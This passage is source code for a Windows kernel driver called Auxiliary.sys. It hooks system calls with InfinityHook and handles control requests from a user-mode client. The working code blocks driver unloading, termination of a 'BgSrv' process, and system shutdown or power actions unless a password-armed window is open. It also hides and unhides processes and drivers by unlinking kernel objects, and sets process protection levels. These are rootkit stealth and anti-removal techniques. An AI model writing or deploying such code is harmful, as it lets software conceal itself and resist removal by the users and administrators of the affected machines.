        return ((NtTerminateProcess_t)g_OriginalNtTerminateProcess)(ProcessHandle, ExitStatus);

    /* 检查是否是终止 BgSrv 进程 */
    if (g_BgSrvPid != NULL)
    {
        PEPROCESS pProcess = NULL;
        /* issue #8: the handle comes from a user-mode syscall, so it must be
         * referenced with the previous access mode (KernelMode made
         * ObReferenceObjectByHandle fail and the BgSrv check never fired).
         * PsProcessType validates the handle type; DesiredAccess 0 skips the
         * access check so terminate-only handles are matched too. */
        if (NT_SUCCESS(ObReferenceObjectByHandle(ProcessHandle, 0,
                                                 *PsProcessType, ExGetPreviousMode(),
                                                 (PVOID *)&pProcess, NULL)))
        {
            HANDLE targetPid = PsGetProcessId(pProcess);
            ObDereferenceObject(pProcess);
            if (targetPid == g_BgSrvPid)
            {
                DbgPrintEx(0, 0, "[Auxiliary] Blocked NtTerminateProcess on BgSrv (PID=%p)\n", g_BgSrvPid);
                return STATUS_ACCESS_DENIED;
            }
        }
    }
    /* 其他进程正常终止 */
    return ((NtTerminateProcess_t)g_OriginalNtTerminateProcess)(ProcessHandle, ExitStatus);
}

static NTSTATUS NTAPI FakeNtShutdownSystem(ULONG ShutdownAction)
{
    /* issue #5: shutdown_now trampoline - 客户端 ARM 后在时间窗内放行一次 */
    if (g_ShutdownPassthrough > 0 &&
        (KeQueryInterruptTime() - g_ShutdownArmTime) < AUX_ARM_TIMEOUT_NS)
    {
        InterlockedDecrement(&g_ShutdownPassthrough);
        DbgPrintEx(0, 0, "[Auxiliary] NtShutdownSystem passthrough (trampoline)\n");
        return ((NtShutdownSystem_t)g_OriginalNtShutdownSystem)(ShutdownAction);
    }
    InterlockedIncrement(&g_BlockedCount);
    DbgPrintEx(0, 0, "[Auxiliary] Blocked NtShutdownSystem\n");
    return STATUS_ACCESS_DENIED;
}

static NTSTATUS NTAPI FakeNtInitiatePowerAction(
    POWER_ACTION Action,
    SYSTEM_POWER_STATE MinSystemState,
    ULONG Flags,
    BOOLEAN Asynchronous)
{
    /* issue #5: 同样支持 shutdown_now trampoline */
    if (g_ShutdownPassthrough > 0 &&
        (KeQueryInterruptTime() - g_ShutdownArmTime) < AUX_ARM_TIMEOUT_NS)
    {
        InterlockedDecrement(&g_ShutdownPassthrough);
        DbgPrintEx(0, 0, "[Auxiliary] NtInitiatePowerAction passthrough (trampoline)\n");
        return ((NtInitiatePowerAction_t)g_OriginalNtInitiatePowerAction)(
            Action, MinSystemState, Flags, Asynchronous);
    }
    /* Only count shutdown-class power actions as blocked shutdown attempts.
     * Sleep/hibernate calls are still blocked, but must not inflate Blocked. */
    if ((ULONG)Action >= 16)
        InterlockedIncrement(&g_BlockedCount);
    DbgPrintEx(0, 0, "[Auxiliary] Blocked NtInitiatePowerAction (action=%lu)\n", (ULONG)Action);
    return STATUS_ACCESS_DENIED;
}

/* ============================================================
 *  InfinityHook 回调函数
 *  在 syscall 入口被调用，可以替换 syscall 函数指针
 * ============================================================ */

void __fastcall InfinityCallback(unsigned long nCallIndex, PVOID *pSsdtAddress)
{
    if (!pSsdtAddress)
        return;

    /* 优先使用函数地址匹配 (MmGetSystemRoutineAddress 成功时) */
    if (!g_UseSyscallIndex)
    {
        if (*pSsdtAddress == g_pNtUnloadDriver)
        {
            g_OriginalNtUnloadDriver = *pSsdtAddress;
            *pSsdtAddress = FakeNtUnloadDriver;
        }
        else if (*pSsdtAddress == g_pNtTerminateProcess)
        {
            g_OriginalNtTerminateProcess = *pSsdtAddress;
            *pSsdtAddress = FakeNtTerminateProcess;
        }
        else if (*pSsdtAddress == g_pNtShutdownSystem)
        {
            g_OriginalNtShutdownSystem = *pSsdtAddress;
            *pSsdtAddress = FakeNtShutdownSystem;
        }
        else if (*pSsdtAddress == g_pNtInitiatePowerAction)
        {
            g_OriginalNtInitiatePowerAction = *pSsdtAddress;
            *pSsdtAddress = FakeNtInitiatePowerAction;
        }
    }
    else
    {
        /* 地址解析失败时，使用 syscall 号匹配 (从 nt-per-syscall.json 提取) */
        if (nCallIndex == g_SyscallUnload)
        {
            g_OriginalNtUnloadDriver = *pSsdtAddress;
            *pSsdtAddress = FakeNtUnloadDriver;
        }
        else if (nCallIndex == g_SyscallTerminate)
        {
            g_OriginalNtTerminateProcess = *pSsdtAddress;
            *pSsdtAddress = FakeNtTerminateProcess;
        }
        else if (nCallIndex == g_SyscallShutdown)
        {
            g_OriginalNtShutdownSystem = *pSsdtAddress;
            *pSsdtAddress = FakeNtShutdownSystem;
        }
        else if (nCallIndex == g_SyscallPowerAction)
        {
            g_OriginalNtInitiatePowerAction = *pSsdtAddress;
            *pSsdtAddress = FakeNtInitiatePowerAction;
        }
    }
}

/* ============================================================
 *  获取 syscall 函数地址
 * ============================================================ */

static bool GetSyscallAddresses()
{
    /* issue #1: 优先使用 KiServiceTable index (syscall 号) 匹配。
     * InfinityHook 的 nCallIndex 直接来自 KiServiceTable 下标，
     * 比 MmGetSystemRoutineAddress 解析出的函数地址更可靠、跨版本更稳。 */
    RTL_OSVERSIONINFOW osvi = {0};
    osvi.dwOSVersionInfoSize = sizeof(osvi);
    if (NT_SUCCESS(RtlGetVersion(&osvi)) && AuxLookupSyscallNumbers(osvi.dwBuildNumber))
    {
        g_UseSyscallIndex = true;
        DbgPrintEx(0, 0, "[Auxiliary] Using KiServiceTable index matching (build %lu)\n", osvi.dwBuildNumber);
        return true;
    }

    /* 回退: 地址匹配 (syscall 表无此 build 时) */
    DbgPrintEx(0, 0, "[Auxiliary] No syscall lookup entry for this build, falling back to address matching\n");
    UNICODE_STRING str;
    ULONG resolvedCount = 0;

    WCHAR nameUnload[] = L"NtUnloadDriver";
    RtlInitUnicodeString(&str, nameUnload);
    g_pNtUnloadDriver = MmGetSystemRoutineAddress(&str);
    if (g_pNtUnloadDriver)
        resolvedCount++;
    DbgPrintEx(0, 0, "[Auxiliary] NtUnloadDriver: %p\n", g_pNtUnloadDriver);

    WCHAR nameTerminate[] = L"NtTerminateProcess";
    RtlInitUnicodeString(&str, nameTerminate);
    g_pNtTerminateProcess = MmGetSystemRoutineAddress(&str);
    if (g_pNtTerminateProcess)
        resolvedCount++;
    DbgPrintEx(0, 0, "[Auxiliary] NtTerminateProcess: %p\n", g_pNtTerminateProcess);

    WCHAR nameShutdown[] = L"NtShutdownSystem";
    RtlInitUnicodeString(&str, nameShutdown);
    g_pNtShutdownSystem = MmGetSystemRoutineAddress(&str);
    if (g_pNtShutdownSystem)
        resolvedCount++;
    DbgPrintEx(0, 0, "[Auxiliary] NtShutdownSystem: %p\n", g_pNtShutdownSystem);

    WCHAR namePower[] = L"NtInitiatePowerAction";
    RtlInitUnicodeString(&str, namePower);
    g_pNtInitiatePowerAction = MmGetSystemRoutineAddress(&str);
    if (g_pNtInitiatePowerAction)
        resolvedCount++;
    DbgPrintEx(0, 0, "[Auxiliary] NtInitiatePowerAction: %p\n", g_pNtInitiatePowerAction);

    /* 全部解析成功才使用地址匹配 */
    if (resolvedCount == 4)
    {
        g_UseSyscallIndex = false;
        DbgPrintEx(0, 0, "[Auxiliary] All 4 syscall addresses resolved, using address matching\n");
        return true;
    }

    DbgPrintEx(0, 0, "[Auxiliary] Only %lu/4 addresses resolved, cannot match reliably\n", resolvedCount);
    return false;
}

/* ============================================================
 *  IOCTL 分发
 * ============================================================ */

static NTSTATUS AuxIoctlDispatch(PDEVICE_OBJECT DeviceObject, PIRP Irp)
{
    UNREFERENCED_PARAMETER(DeviceObject);
    PIO_STACK_LOCATION irpSp = IoGetCurrentIrpStackLocation(Irp);
    NTSTATUS status = STATUS_SUCCESS;
    ULONG info = 0;

    switch (irpSp->Parameters.DeviceIoControl.IoControlCode)
    {
    case IOCTL_AUX_GET_BLOCKED_COUNT:
    {
        if (irpSp->Parameters.DeviceIoControl.OutputBufferLength >= sizeof(ULONG))
        {
            *(PULONG)Irp->AssociatedIrp.SystemBuffer = (ULONG)InterlockedCompareExchange(&g_BlockedCount, 0, 0);
            info = sizeof(ULONG);
        }
        else
        {
            status = STATUS_BUFFER_TOO_SMALL;
        }
        break;
    }

    case IOCTL_AUX_SET_BGSRV_PID:
    {
        if (irpSp->Parameters.DeviceIoControl.InputBufferLength >= sizeof(HANDLE))
        {
            g_BgSrvPid = *(PHANDLE)Irp->AssociatedIrp.SystemBuffer;
            DbgPrintEx(0, 0, "[Auxiliary] BgSrv PID set to %p\n", g_BgSrvPid);
        }
        else
        {
            status = STATUS_BUFFER_TOO_SMALL;
        }
        break;
    }

    case IOCTL_AUX_SET_QUITTING:
    {
        ULONG inLen = irpSp->Parameters.DeviceIoControl.InputBufferLength;
        if (!AuxValidatePassword(Irp->AssociatedIrp.SystemBuffer, inLen)) {
            DbgPrintEx(0, 0, "[Auxiliary] SET_QUITTING denied: password required\n");
            status = STATUS_ACCESS_DENIED;
            break;
        }
        g_Quitting = true;
        /* Restore driver-list links before the client unloads GSH/Auxiliary. */
        AuxRestoreHiddenDrivers();
        DbgPrintEx(0, 0, "[Auxiliary] QUITTING state set - all blocks disabled\n");
        break;
    }

    case IOCTL_AUX_ARM_SHUTDOWN:
    {
        ULONG inLen = irpSp->Parameters.DeviceIoControl.InputBufferLength;
        if (!AuxValidatePassword(Irp->AssociatedIrp.SystemBuffer, inLen)) {
            DbgPrintEx(0, 0, "[Auxiliary] ARM_SHUTDOWN denied: password required\n");
            status = STATUS_ACCESS_DENIED;
            break;
        }
        g_ShutdownArmTime = KeQueryInterruptTime();
        InterlockedExchange(&g_ShutdownPassthrough, 2);
        DbgPrintEx(0, 0, "[Auxiliary] Shutdown passthrough armed (2 attempts, 10s window)\n");
        break;
    }

    case IOCTL_AUX_GET_UNLOAD_STAGE:
    {
        if (irpSp->Parameters.DeviceIoControl.OutputBufferLength >= sizeof(ULONG))
        {
            *(PULONG)Irp->AssociatedIrp.SystemBuffer =
                (ULONG)(g_UnloadStage * 100 + (LONG)KHook::GetStopStage());
            info = sizeof(ULONG);
        }
        else
        {
            status = STATUS_BUFFER_TOO_SMALL;
        }
        break;
    }

    case IOCTL_AUX_GET_DKOM_DIAG:
    {
        if (irpSp->Parameters.DeviceIoControl.OutputBufferLength >= sizeof(AUX_DKOM_DIAG))
        {
            AUX_DKOM_DIAG diag = {};
            diag.LockAddress = (ULONGLONG)g_PspActiveProcessLock;
            diag.LockValue = g_PspActiveProcessLock ?
                *(volatile ULONGLONG*)g_PspActiveProcessLock : 0;
            diag.Candidate1 = g_LockCandidate1;
            diag.Candidate2 = g_LockCandidate2;
            diag.CandidateCount = g_LockCandidateCount;
            diag.LockReady = (g_PspActiveProcessLock && g_AcquirePushLockExclusive &&
                              g_ReleasePushLockExclusive) ? 1 : 0;
            if (g_OffsetActiveProcessLinks < 0)
                g_OffsetActiveProcessLinks = AuxFindActiveProcessLinksOffset();
            diag.LinksOffset = g_OffsetActiveProcessLinks;
            diag.RawLeaCount = g_RawLeaCount;
            diag.RawLea1Flags = g_RawLea1Flags;
            diag.RawLea2Flags = g_RawLea2Flags;
            diag.RawLea1 = g_RawLea1;
            diag.RawLea2 = g_RawLea2;
            diag.NtBase = g_NtBase;
            diag.NtSize = g_NtSize;
            for (ULONG i = 0; i < 8; i++)
                diag.FunctionBytes[i] = g_FunctionBytes[i];
            diag.PsNextProcessAddress = g_PsNextProcessAddress;
            diag.PsNextProcessExAddress = g_PsNextProcessExAddress;
            diag.PsNextProcessThreadAddress = g_PsNextProcessThreadAddress;
            diag.AcquireAddress = (ULONG_PTR)g_AcquirePushLockExclusive;
            diag.ReleaseAddress = (ULONG_PTR)g_ReleasePushLockExclusive;
            diag.ResolveStage = g_ResolveStage;
            diag.NtNextProcessAddress = g_NtNextProcessAddress;
            diag.NtNextLeaCount = g_NtNextLeaCount;
            diag.NtNextCallCount = g_NtNextCallCount;
            for (ULONG i = 0; i < 8; i++)
            {
                diag.NtNextLea[i] = g_NtNextLea[i];
                diag.NtNextLeaFlags[i] = g_NtNextLeaFlags[i];
                diag.NtNextCalls[i] = g_NtNextCalls[i];
            }
            for (ULONG i = 0; i < 16; i++)
                diag.NtNextBytes[i] = g_NtNextBytes[i];
            diag.ServiceEntryRaw = g_ServiceEntryRaw;
            diag.ServiceCandFlags = g_ServiceCandFlags;
            diag.ServiceTable = g_ServiceTable;
            diag.ServiceCand1 = g_ServiceCand1;
            diag.ServiceCand2 = g_ServiceCand2;
            diag.SharedAcquireAddress = (ULONG_PTR)g_AcquirePushLockShared;
            diag.SharedReleaseAddress = (ULONG_PTR)g_ReleasePushLockShared;
            diag.ServiceScanLeaCount = g_ServiceScanLeaCount;
            diag.ServiceScanLea1 = g_ServiceScanLea1;
            diag.ServiceScanLea2 = g_ServiceScanLea2;
            diag.ServiceScanLea1Flags = g_ServiceScanLea1Flags;
            diag.ServiceScanLea2Flags = g_ServiceScanLea2Flags;
            for (ULONG i = 0; i < 8; i++)
                diag.ServiceFnBytes[i] = g_ServiceFnBytes[i];
            diag.ServiceFnCall1 = g_ServiceFnCall1;
            diag.ServiceFnCall2 = g_ServiceFnCall2;
            diag.ServiceCand3 = g_ServiceCand3;
            diag.ServiceSectionRva = g_ServiceSectionRva;
            diag.ServiceSectionChars = g_ServiceSectionChars;
            diag.ServiceRaw0 = g_ServiceRaw0;
            diag.ServiceRaw1 = g_ServiceRaw1;
            diag.ServiceRaw2 = g_ServiceRaw2;
            diag.ServiceRaw3 = g_ServiceRaw3;
            *(PAUX_DKOM_DIAG)Irp->AssociatedIrp.SystemBuffer = diag;
            info = sizeof(diag);
        }
        else
        {
            status = STATUS_BUFFER_TOO_SMALL;
        }
        break;
    }

    case IOCTL_AUX_SET_PROTECTION:
    {
        if (irpSp->Parameters.DeviceIoControl.InputBufferLength >= sizeof(AUX_PROTECTION_INPUT))
        {
            PAUX_PROTECTION_INPUT pIn = (PAUX_PROTECTION_INPUT)Irp->AssociatedIrp.SystemBuffer;
            status = AuxSetProcessProtection(pIn->Pid, pIn->ProtectionLevel);
        }
        else
        {
            status = STATUS_BUFFER_TOO_SMALL;
        }
        break;
    }

    case IOCTL_AUX_HIDE_PROCESS:
    {
        if (irpSp->Parameters.DeviceIoControl.InputBufferLength >= sizeof(AUX_HIDE_INPUT))
        {
            PAUX_HIDE_INPUT pIn = (PAUX_HIDE_INPUT)Irp->AssociatedIrp.SystemBuffer;
            status = AuxHideProcess(pIn->Pid);
        }
        else
        {
            status = STATUS_BUFFER_TOO_SMALL;
        }
        break;
    }

    case IOCTL_AUX_UNHIDE_PROCESS:
    {
        if (irpSp->Parameters.DeviceIoControl.InputBufferLength >= sizeof(AUX_HIDE_INPUT))
        {
            PAUX_HIDE_INPUT pIn = (PAUX_HIDE_INPUT)Irp->AssociatedIrp.SystemBuffer;
            status = AuxUnhideProcess(pIn->Pid);
        }
        else
        {
            status = STATUS_BUFFER_TOO_SMALL;
        }
        break;
    }

    case IOCTL_AUX_HIDE_DRIVER:
    case IOCTL_AUX_UNHIDE_DRIVER:
    {
        if (irpSp->Parameters.DeviceIoControl.InputBufferLength >= sizeof(AUX_HIDE_DRIVER_INPUT))
        {
            AUX_HIDE_DRIVER_INPUT input;
            PAUX_HIDE_DRIVER_INPUT pIn = (PAUX_HIDE_DRIVER_INPUT)Irp->AssociatedIrp.SystemBuffer;
            RtlZeroMemory(&input, sizeof(input));
            for (ULONG i = 0; i < 63 && pIn->Name[i]; i++)
                input.Name[i] = pIn->Name[i];
            if (irpSp->Parameters.DeviceIoControl.IoControlCode == IOCTL_AUX_HIDE_DRIVER)
                status = AuxHideDriver(input.Name);
            else
                status = AuxUnhideDriver(input.Name);
        }
        else
        {
            status = STATUS_BUFFER_TOO_SMALL;
        }
        break;
    }

    default:
        status = STATUS_INVALID_DEVICE_REQUEST;
        break;
    }

    Irp->IoStatus.Status = status;
    Irp->IoStatus.Information = info;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return status;
}

/* ============================================================
 *  创建/关闭处理
 * ============================================================ */

static NTSTATUS AuxCreateClose(PDEVICE_OBJECT DeviceObject, PIRP Irp)
{
    UNREFERENCED_PARAMETER(DeviceObject);
    Irp->IoStatus.Status = STATUS_SUCCESS;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return STATUS_SUCCESS;
}

/* ============================================================
 *  驱动卸载
 * ============================================================ */

VOID DriverUnload(PDRIVER_OBJECT driver)
{
    RecordUnloadStage(1);
    DbgPrintEx(0, 0, "[Auxiliary] Unloading Auxiliary.sys\n");

    /* Restore hidden processes and drivers before tearing down lists. */
    AuxShutdownProcessHiding();
    AuxShutdownDriverHiding();

    /* 停止 InfinityHook */
    KHook::Stop();
    RecordUnloadStage(2);

    /* 等待所有 CPU 退出 hook 回调，避免卸载后仍有 CPU 执行已释放的回调
     * GetCpuClock 恢复后，已进入回调的 CPU 可能仍在执行 InfinityCallback。
     * 等待 10s 确保所有并发实例退出。
     */
    /* KHook::Stop drains active callbacks without using a timer delay. */
    RecordUnloadStage(3);
    DbgPrintEx(0, 0, "[Auxiliary] Active hook callbacks drained\n");

    /* 删除符号链接和设备对象 */
    if (g_DosDeviceName.Buffer)
    {
        IoDeleteSymbolicLink(&g_DosDeviceName);
        g_DosDeviceName.Buffer = NULL;
        g_DosDeviceName.Length = 0;
        g_DosDeviceName.MaximumLength = 0;
        DbgPrintEx(0, 0, "[Auxiliary] Deleting SymbolicLink\n");
    }
    if (driver && driver->DeviceObject)
    {
        DbgPrintEx(0, 0, "[Auxiliary] Deleting device %p\n", driver->DeviceObject);
        IoDeleteDevice(driver->DeviceObject);
        driver->DeviceObject = NULL;
    }

    DbgPrintEx(0, 0, "[Auxiliary] Auxiliary.sys unloaded\n");
}

/* ============================================================
 *  DriverEntry
 * ============================================================ */

EXTERN_C
NTSTATUS
DriverEntry(
    PDRIVER_OBJECT driver,
    PUNICODE_STRING registe)
{
    UNREFERENCED_PARAMETER(registe);
    NTSTATUS status;
    UNICODE_STRING deviceName;

    DbgPrintEx(0, 0, "[Auxiliary] Auxiliary.sys loading (InfinityHook syscall interceptor)\n");

    /* 设置卸载例程 */
    driver->DriverUnload = DriverUnload;

    /* 设置分发例程 */
    driver->MajorFunction[IRP_MJ_CREATE] = AuxCreateClose;
    driver->MajorFunction[IRP_MJ_CLOSE] = AuxCreateClose;
    driver->MajorFunction[IRP_MJ_DEVICE_CONTROL] = AuxIoctlDispatch;

    /* 创建设备对象 */
    RtlInitUnicodeString(&deviceName, AUX_DEVICE_NAME);
    status = IoCreateDevice(driver, 0, &deviceName,
                            FILE_DEVICE_UNKNOWN, FILE_DEVICE_SECURE_OPEN, FALSE,
                            &g_DeviceObject);
    if (!NT_SUCCESS(status))
    {
        DbgPrintEx(0, 0, "[Auxiliary] IoCreateDevice failed: 0x%X\n", status);
        return status;
    }

    /* 创建符号链接 */
    RtlInitUnicodeString(&g_DosDeviceName, AUX_DOS_DEVICE_NAME);
    status = IoCreateSymbolicLink(&g_DosDeviceName, &deviceName);
    if (!NT_SUCCESS(status))
    {
        DbgPrintEx(0, 0, "[Auxiliary] IoCreateSymbolicLink failed: 0x%X\n", status);
        IoDeleteDevice(g_DeviceObject);
        return status;
    }

    DbgPrintEx(0, 0, "[Auxiliary] Auxiliary.sys loaded, initializing InfinityHook...\n");

    status = ExInitializeResourceLite(&g_HiddenProcessesResource);
    if (!NT_SUCCESS(status))
        goto InitializationFailed;
    g_HiddenProcessesInitialized = TRUE;
    status = ExInitializeResourceLite(&g_HiddenDriversResource);
    if (!NT_SUCCESS(status))
        goto InitializationFailed;
    g_HiddenDriversInitialized = TRUE;
    status = PsSetCreateProcessNotifyRoutine(AuxProcessNotify, FALSE);
    if (!NT_SUCCESS(status))
        goto InitializationFailed;

    /* Resolve the system process-list push lock so DKOM mutations are
     * serialized with PsGetNextProcess enumeration and process creation/exit. */
    AuxInitActiveProcessLock();

    /* 直接在 DriverEntry 中初始化并启动 KHook，不需要单独的 IOCTL */
    if (!GetSyscallAddresses())
    {
        DbgPrintEx(0, 0, "[Auxiliary] GetSyscallAddresses failed\n");
        status = STATUS_NOT_FOUND;
        goto InitializationFailed;
    }

    if (!KHook::Initialize(InfinityCallback))
    {
        DbgPrintEx(0, 0, "[Auxiliary] KHook::Initialize failed\n");
        status = STATUS_UNSUCCESSFUL;
        goto InitializationFailed;
    }

    if (!KHook::Start())
    {
        DbgPrintEx(0, 0, "[Auxiliary] KHook::Start failed\n");
        KHook::Stop();
        status = STATUS_UNSUCCESSFUL;
        goto InitializationFailed;
    }

    DbgPrintEx(0, 0, "[Auxiliary] InfinityHook started successfully\n");

    return STATUS_SUCCESS;

InitializationFailed:
    AuxShutdownProcessHiding();
    AuxShutdownDriverHiding();
    IoDeleteSymbolicLink(&g_DosDeviceName);
    IoDeleteDevice(g_DeviceObject);
    return status;
}
